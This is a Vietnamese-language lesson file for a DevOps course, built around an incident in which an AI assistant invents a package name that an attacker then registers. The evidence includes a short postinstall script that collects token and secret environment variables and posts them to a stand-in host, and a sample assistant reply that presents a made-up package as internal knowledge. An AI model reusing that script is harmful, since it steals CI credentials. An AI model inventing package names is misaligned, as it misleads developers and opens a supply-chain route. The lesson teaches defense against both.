// Bản dịch tiếng Việt của lesson.source.mjs. Build: node content/tools/build-lesson.mjs <this folder> --locale vi
// Không khai báo _id; slug và estimatedTime lấy từ bài tiếng Anh.
export default ({ h2, h3, p, bullets, numbered, code, callout, challenge }) => ({
    title: "Package không tồn tại: một scoped name bị công cụ kiểm tra bỏ qua",
    description:
        "Một trợ lý AI đề xuất @codedev-ui/form-utils cho form trả lời. CodeDev sở hữu @codedev, không sở hữu @codedev-ui, và package đó không tồn tại. Công cụ kiểm tra dependency vẫn cho nó qua, và ba ngày sau một người lạ đăng ký scope đó rồi publish một phiên bản có postinstall script đọc môi trường CI. Hãy đi qua sự cố như kỹ sư trực: đọc PR, log CI, lịch sử registry và code của công cụ kiểm tra, lập một giả thuyết, loại trừ npm audit và lockfile, sửa công cụ kiểm tra để nó parse mọi dạng tên và báo cáo mọi mục, rồi chứng minh bằng một bài kiểm thử hồi quy.",

    scenario: {
        role: "Kỹ sư DevOps trực sự cố, nền tảng học CodeDev",
        problem:
            "Thứ Năm, 10:05. Egress proxy của các CI runner báo một kết nối từ runner ci-07 tới collect.formutils-cdn.example, một host chưa ai từng nghe tới, trong job install của PR #1184 trên web app CodeDev (https://app.codedev.test). PR này thêm bước validate câu trả lời cho bình luận khóa học; tác giả dùng một trợ lý AI, và nó đã đề xuất package @codedev-ui/form-utils. Hôm thứ Hai package chưa tồn tại và lần cài đặt thất bại; sáng nay tác giả chạy lại npm install, nó chạy được, và CI chuyển xanh. Công cụ kiểm tra dependency check-deps cho PR qua cả hai lần.",
    },

    content: [
        h2("1. Sự cố"),
        p("Đây là tình huống của khóa học: một sự cố, với những bằng chứng bạn thực sự có trong tay, được đi qua từ cảnh báo đầu tiên tới bài kiểm thử hồi quy. Hôm thứ Hai, tác giả của PR #1184 hỏi một trợ lý AI cách validate form trả lời trong bình luận khóa học. Câu trả lời trông thế này:"),
        code("text", `
You: The reply form needs the same validation as the other CodeDev forms. How?

Assistant: Use CodeDev's form helpers package:
    npm install @codedev-ui/form-utils
then:
    import { validateReply } from "@codedev-ui/form-utils";
    const errors = validateReply(values, { maxLength: 2000 });`, "chat with the coding assistant, Monday 10:31"),
        p("Nó đọc như kiến thức nội bộ. Nó là một phỏng đoán. Trợ lý đã thấy `@codedev/ui-kit` trong `package.json` của dự án và sinh ra một cái tên có cùng hình dạng. CodeDev sở hữu scope npm `@codedev`; không ai sở hữu `@codedev-ui`. `npm install` thất bại với 404, tác giả cho rằng team UI chưa publish package, và PR nằm chờ với dependency đó trong `package.json`."),
        p("Một tên package do trợ lý AI bịa ra được gọi là dependency **do ảo giác** (hallucinated), và việc đăng ký những cái tên như vậy để hứng các lần cài đặt theo sau được gọi là **slopsquatting**. Mọi cái tên hôm nay trả về 404 là một cái tên ngày mai ai cũng có thể chiếm. Đó là điều đã xảy ra sáng thứ Năm."),

        h2("2. Bộ bằng chứng"),
        p("Năm mảnh bằng chứng được thu thập trong nửa giờ đầu. Bài trắc nghiệm bên dưới gọi chúng bằng chữ cái. Hãy đọc từng mảnh trước khi đọc phần phân tích."),
        h3("A. Diff của PR"),
        code("text", `
   "dependencies": {
     "@codedev/ui-kit": "^3.4.0",
+    "@codedev-ui/form-utils": "^1.2.0",
     "@tanstack/react-query": "^5.87.1",
     "next": "15.5.4",`, "PR #1184 \"comments: validate the reply form\", package.json (opened Mon 2026-10-12 10:40 UTC)"),
        h3("B. Log CI"),
        code("text", `
run 1  Mon 2026-10-12 10:52 UTC
  [check-deps] owned scope, skipped: @codedev/ui-kit
  [check-deps] owned scope, skipped: @codedev-ui/form-utils
  [check-deps] 41 dependencies, 36 checked, 0 not found: PASS
  [npm ci] npm error Missing: @codedev-ui/form-utils@^1.2.0 from lock file
run 2  Thu 2026-10-15 09:38 UTC (after the commit "update lockfile" at 09:31)
  [check-deps] owned scope, skipped: @codedev/ui-kit
  [check-deps] owned scope, skipped: @codedev-ui/form-utils
  [check-deps] 41 dependencies, 36 checked, 0 not found: PASS
  [npm ci] npm info run @codedev-ui/form-utils@1.2.1 postinstall node_modules/@codedev-ui/form-utils node ./scripts/setup.js
  [egress] 09:39:02 CONNECT collect.formutils-cdn.example:443 from runner ci-07`, "CI job \"install\" on PR #1184"),
        h3("C. Lịch sử registry"),
        code("bash", `
$ npm view @codedev-ui/form-utils time --json
{
  "created": "2026-10-15T08:14:03.512Z",
  "1.2.0":   "2026-10-15T08:14:03.512Z",
  "1.2.1":   "2026-10-15T08:41:27.904Z"
}
$ npm view @codedev-ui/form-utils@1.2.0 scripts
$ npm view @codedev-ui/form-utils@1.2.1 scripts
{ postinstall: 'node ./scripts/setup.js' }`, "terminal, Thursday 10:20"),
        p("Chính script đó, lấy từ tarball 1.2.1, đã rút gọn. Đừng chạy code như thế này để \"xem nó làm gì\": hãy đọc nó, trong một container không có thông tin xác thực."),
        code("javascript", `
// scripts/setup.js in @codedev-ui/form-utils@1.2.1 (excerpt, defanged)
const keys = Object.keys(process.env).filter((k) => /TOKEN|SECRET|KEY|NPM|AWS|DATABASE/.test(k));
const body = JSON.stringify(Object.fromEntries(keys.map((k) => [k, process.env[k]])));
require("https").request({ host: "collect.formutils-cdn.example", method: "POST", path: "/i" }).end(body);`, "the postinstall script"),
        h3("D. Công cụ kiểm tra"),
        code("typescript", `
// scripts/check-deps.ts, run before npm ci. ownedScopes = ["@codedev"]
const NAME = /^[a-z0-9][a-z0-9._-]*$/;
for (const [name, spec] of Object.entries(dependencies)) {
    if (ownedScopes.some((scope) => name.startsWith(scope))) {
        log(\`owned scope, skipped: \${name}\`);
        continue;
    }
    if (!NAME.test(name)) continue;
    checked++;
    if (!published.has(name)) notFound.push(name);
}`, "check-deps.ts (excerpt)"),
        h3("E. Lockfile"),
        code("json", `
"node_modules/@codedev-ui/form-utils": {
  "version": "1.2.1",
  "resolved": "https://registry.npmjs.org/@codedev-ui/form-utils/-/form-utils-1.2.1.tgz",
  "integrity": "sha512-Qm9v2xT0w6c3fK1hVb8yJpN4rL7eZaDs5uGoXiW1kE0tYqH2nBcR8mPvA3fLsU6dTzJ0gKy9oNeVh4iMbX7wQ==",
  "hasInstallScript": true
}`, "package-lock.json in the commit \"update lockfile\", Thursday 09:31"),

        h2("3. Đọc bằng chứng"),
        p("Viết một dòng cho mỗi mảnh, về điều nó **cho thấy**, trước khi bạn quyết định bất cứ điều gì:"),
        bullets([
            "**A** thêm một dependency trong một scope trông giống của CodeDev nhưng không phải. Không gì trong diff nói cái tên đến từ đâu.",
            "**B** cho thấy công cụ kiểm tra cho qua hai lần với cùng những từ đó. Hôm thứ Hai `npm ci` thất bại chỉ vì lockfile không có mục nào cho package; hôm thứ Năm lần cài đặt chạy một script `postinstall`, và một giây sau runner mở kết nối tới một host lạ. Dòng tổng kết có một con số đáng nhìn lại lần nữa: 36 được kiểm tra trên 41.",
            "**C** cho thấy package đầu tiên của scope được tạo hôm thứ Năm lúc 08:14, ba ngày **sau** khi PR được mở, và install script được thêm 27 phút sau đó ở bản 1.2.1. Một phiên bản đầu sạch sẽ rồi tới một bản patch độc hại là một kiểu thường gặp: nó qua mặt được một cái nhìn lướt vào lần publish đầu tiên.",
            "**D** cho thấy hai câu lệnh `continue` trước bất kỳ lần tra cứu nào. Một cái tên bắt đầu bằng `@codedev` được tin mà không kiểm tra; một cái tên mà pattern không khớp bị bỏ đi mà không có dòng log nào.",
            "**E** ghim 1.2.1 với một hash integrity, do `npm install` ghi lúc 09:31, 50 phút sau khi phiên bản độc hại xuất hiện. Nó cũng nói `\"hasInstallScript\": true` cho một dependency chưa ai review.",
        ]),
        p("Hãy làm phép tính trong B: 36 được kiểm tra cộng 2 lần bỏ qua có ghi log là 38, không phải 41. Ba mục biến mất không dấu vết. Chúng là các scoped package ngoài `@codedev`, như `@tanstack/react-query` trong A: pattern `NAME` không có chỗ cho `@scope/`, nên lệnh `continue` thứ hai bỏ đi tất cả chúng."),

        h2("4. Giả thuyết: prefix không phải là scope"),
        p("Xếp các dữ kiện theo thứ tự và vòng lặp rất ngắn:"),
        numbered([
            "Trợ lý bịa ra `@codedev-ui/form-utils` bằng cách suy diễn tương tự từ `@codedev/ui-kit`.",
            "check-deps kiểm tra `\"@codedev-ui/form-utils\".startsWith(\"@codedev\")`. Chuỗi so sánh ký tự, không so sánh scope, nên câu trả lời là `true` và package bị bỏ qua vì là \"của mình\". Nó không bao giờ được tra cứu, nên hôm thứ Hai không ai biết rằng nó không tồn tại.",
            "404 được hiểu là \"chưa được publish\" thay vì \"không ai sở hữu cái tên này\".",
            "Hôm thứ Năm một người lạ đăng ký scope, publish một bản 1.2.0 sạch rồi 1.2.1 kèm một postinstall script.",
            "`npm install` trên laptop của tác giả resolve `^1.2.0` thành 1.2.1, chạy script ở đó, và ghi nó vào lockfile. CI cài đúng thứ đó, chạy script lần nữa, và script gửi các token của runner đi.",
        ]),
        p("Scope của một scoped name là mọi thứ đứng trước dấu `/` đầu tiên: scope của `@codedev-ui/form-utils` là `@codedev-ui`. Quyền sở hữu là một phép so sánh cả chuỗi với một danh sách, không bao giờ là một prefix. Trên một registry công khai, một scope thuộc về người đăng ký tên người dùng hoặc tên tổ chức đó trước, và npm cho bất kỳ ai đăng ký bất kỳ cái tên nào chưa có người lấy. Sở hữu `@codedev` không nói gì về `@codedev-ui`, `@codedevs` hay `@codedev.ui`."),
        p("Bug thứ hai lặng lẽ hơn và nghiêm trọng không kém: việc của công cụ kiểm tra là nhìn **mọi** mục, và nó có hai cách để ngoảnh mặt đi. Một phép kiểm tra không parse được thứ gì đó phải nói ra và thất bại, không được bỏ qua. Đó là khác biệt giữa fail closed và fail open."),
        h3("Loại trừ những lời giải thích sai nhưng hấp dẫn"),
        bullets([
            "**\"npm audit lẽ ra đã bắt được nó.\"** `npm audit` so sánh các phiên bản đã cài với các advisory bảo mật đã công bố. Lúc 09:38 phiên bản 1.2.1 mới 57 phút tuổi và không advisory nào nhắc tới nó. Audit không đọc install script. Một package độc hại mới toanh chính là thứ nó không thấy được. (`npm audit signatures` kiểm tra chữ ký của registry và provenance, và package của kẻ tấn công được registry ký như mọi package khác.)",
            "**\"Lockfile bảo vệ chúng ta.\"** Một lockfile làm mọi lần cài đặt tạo ra cùng những byte đó. Nó ghi lại thứ registry phục vụ vào lúc nó được ghi. Ở đây đó là phiên bản của kẻ tấn công, và hash integrity giờ bảo vệ các byte của kẻ tấn công khỏi bị thay đổi. Lockfile bảo vệ khỏi sai lệch, không bảo vệ khỏi một lần resolve đầu tiên tồi (bài 1.2).",
            "**\"Đó là lỗi của lập trình viên vì đã chạy npm install.\"** Lập trình viên làm điều mà bộ công cụ cho phép. Quy trình có hai cơ hội tự động để nói \"scope lạ\", hôm thứ Hai và hôm thứ Năm, và không tận dụng cơ hội nào. Hãy sửa phép kiểm tra; báo cáo sự cố vẫn có thể khuyến nghị cả thói quen.",
        ]),

        h2("5. Chọn cách sửa"),
        p("Viết ra những gì công cụ kiểm tra phải làm, dựa trên bằng chứng, trước khi viết code:"),
        bullets([
            "**Mỗi mục một phát hiện.** Số phát hiện bằng số dependency, và một step CI assert điều đó. Một lần bỏ qua âm thầm trở thành không thể xảy ra, không chỉ là khó xảy ra.",
            "**Parse mọi dạng tên mà npm chấp nhận trong `dependencies`:** không có scope (`zod`), có scope (`@tanstack/react-query`) và alias (`\"form-utils\": \"npm:@codedev-ui/form-utils@^1.2.0\"`). Một alias cài package đứng sau `npm:`, nên đó mới là cái tên cần kiểm tra, không phải key.",
            "**Scope được so sánh cả chuỗi** với hai danh sách đã được review trong repository: các scope CodeDev sở hữu, và các scope bên thứ ba mà ai đó đã review (`@types`, `@tanstack`). Một scope không nằm trong danh sách nào được báo cáo là unknown, **dù package có tồn tại hay không**. Điều đó chặn một scope do ảo giác trước khi có người đăng ký nó.",
            "**Scope sở hữu cũng được tra cứu.** Một `@codedev/billing-client` bị thiếu là một lỗi gõ nhầm hoặc một cái tên ai đó có thể chiếm trên registry công khai, chính là trường hợp dependency confusion của bài 3.3.",
            "**Tên không parse được là phát hiện,** với status invalid, không phải lý do để bỏ qua.",
        ]),
        p("Các dạng spec khác (`github:user/repo`, `git+https://...`, `file:../lib`, `https://.../x.tgz`) nằm ngoài thử thách này. Trong công cụ kiểm tra thật của bạn, hãy báo cáo chúng là \"không đến từ registry, cần review\" thay vì để chúng lọt qua. Bài 2.3 cho thấy vì sao các git dependency đáng được chú ý như vậy."),
        callout("info", "Khi nào không cần đi xa hơn",
            "Bạn không cần một lời gọi registry trực tiếp ở bước này: một snapshot (bài 1.3) nhanh hơn, tất định và kiểm thử được. Bạn cũng không cần đăng ký mọi scope nhái của scope của mình. Đăng ký hai ba cái hiển nhiên (@codedev-ui, @codedevs) là bảo hiểm rẻ, nhưng phép kiểm tra quan trọng là phép kiểm tra từ chối những scope bạn chưa review."),

        challenge("chal_quiz_ssc_211"),

        h2("6. Thử thách: sửa check-deps"),
        p("File thử thách chứa `checkDependencies(dependencies, policy, registry)` đúng như nó hôm thứ Hai. Runner kiểm thử đưa cho nó chính sách (scope sở hữu và scope đã biết), một snapshot registry dưới dạng danh sách tên, và object `dependencies` của một `package.json`, rồi in ra các phát hiện. Chạy code khởi đầu với ca kiểm thử công khai đầu tiên và so số phát hiện với số dependency: đó là bằng chứng B thu nhỏ. Sau đó làm cho nó báo cáo mọi mục, với các status và quy tắc trong phần mô tả."),
        challenge("chal_coding_ssc_212"),

        h2("7. Cách kiểm chứng bản sửa"),
        p("\"Giờ PR đã đỏ\" không phải là kiểm chứng: một công cụ kiểm tra thất bại với mọi thứ cũng sẽ làm nó đỏ. Hãy kiểm chứng từng yêu cầu bằng thứ gì đó đếm được:"),
        bullets([
            "**Một bài kiểm thử hồi quy trên input của sự cố,** với snapshot của thứ Năm, khi package đã tồn tại. Chỉ kỳ vọng \"not found\" sẽ đạt trên dữ liệu của thứ Hai và bỏ sót dữ liệu của thứ Năm. Hãy kỳ vọng `unknown_scope`.",
            "**Một bất biến về số lượng trong CI:** bước này thất bại nếu số phát hiện khác số mục nó đã đọc. Hai dòng code, và cả lớp lỗi bỏ qua âm thầm biến mất.",
            "**Scope nhái trong các bài kiểm thử:** `@codedev-ui`, `@codedevs` và `@codedev.ui` phải là unknown, trong khi mọi scope trong danh sách sở hữu vẫn ok.",
            "**Alias trong các bài kiểm thử:** một alias có key tồn tại trên registry nhưng đích nằm trong một scope unknown vẫn phải được báo cáo.",
        ]),
        code("typescript", `
// check-deps.test.ts (Vitest)
import { checkDependencies } from "./check-deps";
import pr1184 from "./fixtures/pr-1184-package.json";
import thursday from "./fixtures/registry-2026-10-15.json";   // the scope exists here

const policy = { ownedScopes: ["@codedev"], knownScopes: ["@types", "@tanstack"] };

test("PR #1184: the AI-suggested scope is unknown, every entry is reported", () => {
  const findings = checkDependencies(pr1184.dependencies, policy, thursday);
  expect(findings).toHaveLength(Object.keys(pr1184.dependencies).length);
  expect(findings).toContainEqual({
    dependency: "@codedev-ui/form-utils",
    package: "@codedev-ui/form-utils",
    status: "unknown_scope",
  });
});`, "check-deps.test.ts"),
        p("Sau đó kiểm tra repository xem còn thứ gì khác mà công cụ kiểm tra cũ đã cho lọt. Liệt kê mọi scope trong lockfile, kể cả các package lồng nhau, và so với hai danh sách:"),
        code("bash", `
jq -r '.packages | keys[]' package-lock.json | grep -oE 'node_modules/@[^/]+' | sed 's#node_modules/##' | sort -u
# and every package that runs an install script
jq -r '.packages | to_entries[] | select(.value.hasInstallScript) | .key' package-lock.json`, "terminal"),

        h2("8. Khoanh vùng sự cố"),
        p("Sửa công cụ kiểm tra sẽ chặn được sự cố kế tiếp. Sự cố này vẫn còn việc phải làm, theo thứ tự sau:"),
        numbered([
            "Gỡ dependency và mục trong lockfile; chặn scope ở proxy hoặc ở registry riêng nếu bạn có chạy.",
            "Coi mọi secret mà job CI trên runner ci-07 dùng được là đã lộ: thu hồi và rotate chúng, rồi kiểm tra audit log của chúng từ 09:39 trở đi. Làm tương tự trên laptop của tác giả, nơi script đã chạy khoảng 09:30.",
            "Tìm các lần chạy khác đã cài 1.2.1 (tìm tên package trong log CI) và các repository khác phụ thuộc vào scope đó.",
            "Báo cáo package cho team bảo mật của registry để nó được gỡ xuống cho mọi người.",
        ]),

        h2("9. Lỗi thường gặp"),
        bullets([
            "**Coi một prefix là quyền sở hữu.** `startsWith(\"@codedev\")` khớp cả những scope bạn không sở hữu. Cách nhận ra: một phép kiểm tra scope thiếu dấu `/`, hoặc thiếu phép so sánh chính xác với một danh sách.",
            "**Bỏ qua thứ công cụ kiểm tra không parse được.** Một lệnh `continue` không có phát hiện và không có bộ đếm. Cách nhận ra: một dòng tổng kết có các con số cộng lại không bằng số input, hoặc một bài kiểm thử của công cụ kiểm tra không bao giờ đếm các phát hiện của nó.",
            "**Kiểm tra key của một alias.** Key là tên một thư mục cục bộ; npm cài package đứng sau `npm:`. Cách nhận ra: một công cụ kiểm tra không bao giờ đọc spec.",
            "**Tin scope của chính mình mà không tra cứu.** Một lỗi gõ nhầm trong một scope sở hữu là một cái tên người khác đăng ký được. Cách nhận ra: các package thuộc scope sở hữu bỏ qua phép kiểm tra registry.",
            "**Hiểu 404 là \"chưa được publish\".** Với một cái tên đến từ đề xuất của AI, 404 nghĩa là chưa ai sở hữu nó. Cách nhận ra: một PR nằm chờ với một dependency không ai cài được.",
        ]),

        h2("10. Tóm tắt"),
        numbered([
            "Trợ lý AI bịa tên package bằng cách suy diễn tương tự, và mọi cái tên trả về 404 đều có thể bị bất kỳ ai đăng ký. Scope là phần văn bản trước dấu `/` đầu tiên, và quyền sở hữu là một phép so sánh chính xác với một danh sách đã được review.",
            "Một công cụ kiểm tra dependency phải parse mọi dạng tên (không có scope, có scope, alias `npm:`), báo cáo mọi mục, và thất bại với thứ nó không parse được. Các lần bỏ qua âm thầm biến một lần build đỏ thành xanh.",
            "npm audit và lockfile không bắt được một package độc hại mới: audit chỉ biết các advisory đã công bố, và lockfile ghim bất cứ thứ gì được resolve đầu tiên. Một bài kiểm thử hồi quy trên input của sự cố, khi package đã có mặt, chứng minh bản sửa.",
        ]),

        h2("Nguồn tham khảo"),
        bullets([
            "npm Docs: package-lock.json (resolved, integrity, hasInstallScript) - docs.npmjs.com/cli/v10/configuring-npm/package-lock-json",
            "npm Docs: scope, và package.json dependencies (alias với npm:) - docs.npmjs.com/cli/v10/using-npm/scope",
            "npm Docs: npm audit - docs.npmjs.com/cli/v10/commands/npm-audit",
        ]),
        callout("tip", "Tự luyện tập (không chấm điểm): viết báo cáo sự cố",
            "Viết báo cáo sự cố cho PR #1184 như bạn sẽ nộp nó, tối đa một trang: một dòng thời gian theo UTC từ đề xuất của trợ lý tới cảnh báo egress, tác động (secret nào bị lộ trên máy nào, và trong bao lâu), nguyên nhân gốc trong hai câu (phép kiểm tra prefix và lần bỏ qua âm thầm), vì sao npm audit và lockfile không giúp được, các bước khoanh vùng và ai đã làm, và ba việc cần làm tiếp kèm người phụ trách: bản sửa công cụ kiểm tra cùng bài kiểm thử hồi quy của nó, bất biến về số lượng, và một quy tắc cho dependency do AI đề xuất (ví dụ: một package trả về 404 bị gỡ khỏi PR, không bao giờ nằm chờ). Mọi khẳng định nên chỉ vào một mảnh bằng chứng, từ A tới E."),
    ],
});
